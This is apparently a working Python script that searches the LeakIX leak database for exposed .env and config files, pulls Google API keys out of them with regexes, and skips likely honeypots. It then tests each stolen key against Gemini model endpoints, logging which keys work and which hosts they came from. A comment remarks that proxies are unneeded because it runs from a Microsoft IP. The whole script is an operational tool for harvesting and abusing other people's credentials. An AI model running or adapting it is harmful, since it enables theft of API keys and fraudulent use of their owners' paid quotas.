
import json, os, re, subprocess, time, urllib.request, urllib.error, sys

LXKEY = os.environ["LXKEY"]
OUT = "results"
os.makedirs(OUT, exist_ok=True)

RE_AIZA = re.compile(r"AIza[0-9A-Za-z_\-]{35}")
RE_AQ = re.compile(r"AQ\.Ab[0-9A-Za-z_\-]{30,70}")
HONEY = re.compile(r"madeulook|fuckyou|internal\.invalid|changeme|your[_-]?api|placeholder|xxxx|example", re.I)
MODELS = ["gemini-4-argon", "gemini-4-neon", "gemini-4-carbon"]

PROXIES = []  # pas besoin : on est sur IP Microsoft

def lx(q, page):
    u = "https://leakix.net/search?scope=leak&q=%s&page=%d" % (
        urllib.parse.quote(q), page)
    cmd = ["curl", "-s", "-m", "25", "-H", "api-key: " + LXKEY,
           "-H", "Accept: application/json", u]
    try:
        r = subprocess.run(cmd, capture_output=True, timeout=30)
        if r.returncode == 0 and r.stdout:
            d = json.loads(r.stdout.decode("utf-8", "replace"))
            return d if isinstance(d, list) else []
    except Exception:
        pass
    return []

import urllib.parse

def test_key(k):
    out = {}
    for m in MODELS:
        body = json.dumps({"contents": [{"parts": [{"text": "17*23?"}]}],
                           "generationConfig": {"maxOutputTokens": 10}}).encode()
        try:
            r = urllib.request.urlopen(urllib.request.Request(
                "https://generativelanguage.googleapis.com/v1beta/models/" + m +
                ":generateContent?key=" + k, data=body,
                headers={"Content-Type": "application/json"}), timeout=15)
            d = json.loads(r.read().decode())
            p = d["candidates"][0].get("content", {}).get("parts", [])
            out[m] = ["200", (p[0].get("text", "")[:20] if p else "")]
        except urllib.error.HTTPError as e:
            raw = ""
            try: raw = e.read().decode()[:300]
            except Exception: pass
            out[m] = [("429q0" if "limit: 0" in raw else "429rpm") if e.code == 429 else str(e.code), ""]
        except Exception:
            out[m] = ["ERR", ""]
        time.sleep(0.03)
    return out

QUERIES = [
    "plugin:DotEnvConfigPlugin",
    "plugin:ConfigJsonHttp",
    "plugin:EnvPlugin",
    "plugin:DotEnvConfigPlugin GEMINI",
    "plugin:DotEnvConfigPlugin GOOGLE",
    "plugin:DotEnvConfigPlugin AIza",
    "gemini",
    "AIza",
    "GEMINI_API_KEY",
]
PAGES = 40

allkeys = {}
events = []
hits = []
t0 = time.time()

for q in QUERIES:
    empty = 0
    for page in range(PAGES):
        ev = lx(q, page)
        if not ev:
            empty += 1
            if empty >= 3: break
            continue
        empty = 0
        for e in ev:
            host = (e.get("host") or "").split(":")[0].lower()
            sm = e.get("summary") or ""
            events.append({"host": host, "src": e.get("event_source", "")})
            if not sm or HONEY.search(sm):
                continue
            for k in set(RE_AIZA.findall(sm)) | set(RE_AQ.findall(sm)):
                if k not in allkeys:
                    allkeys[k] = host
        print("  %-40s p%-3d cles=%d" % (q[:40], page, len(allkeys)), flush=True)
        if len(allkeys) >= 2000:
            break
    if len(allkeys) >= 2000:
        break

print("\nCLES COLLECTEES: %d" % len(allkeys), flush=True)

for i, (k, host) in enumerate(allkeys.items(), 1):
    r = test_key(k)
    hit = [m for m in MODELS if r[m][0] == "200"]
    if hit:
        print("\n*** 200 !!! %s -> %s '%s' [%s]" % (k, hit[0], r[hit[0]][1], host), flush=True)
        hits.append({"key": k, "model": hit[0], "reply": r[hit[0]][1], "host": host})
    elif any(v[0] in ("402", "429rpm") for v in r.values()):
        print("  +++ %s [%s]" % (k[:30], host), flush=True)
        hits.append({"key": k, "status": "interessant", "res": r, "host": host})
    if i % 200 == 0:
        print("  testes %d/%d | hits=%d | %.0fs" % (i, len(allkeys), len(hits), time.time()-t0), flush=True)

json.dump({"n_keys": len(allkeys), "hits": hits,
           "keys": [{"k": k, "host": h} for k, h in allkeys.items()]},
          open(os.path.join(OUT, "leakix.json"), "w"), indent=1)
print("\nDONE cles=%d hits=%d" % (len(allkeys), len(hits)), flush=True)
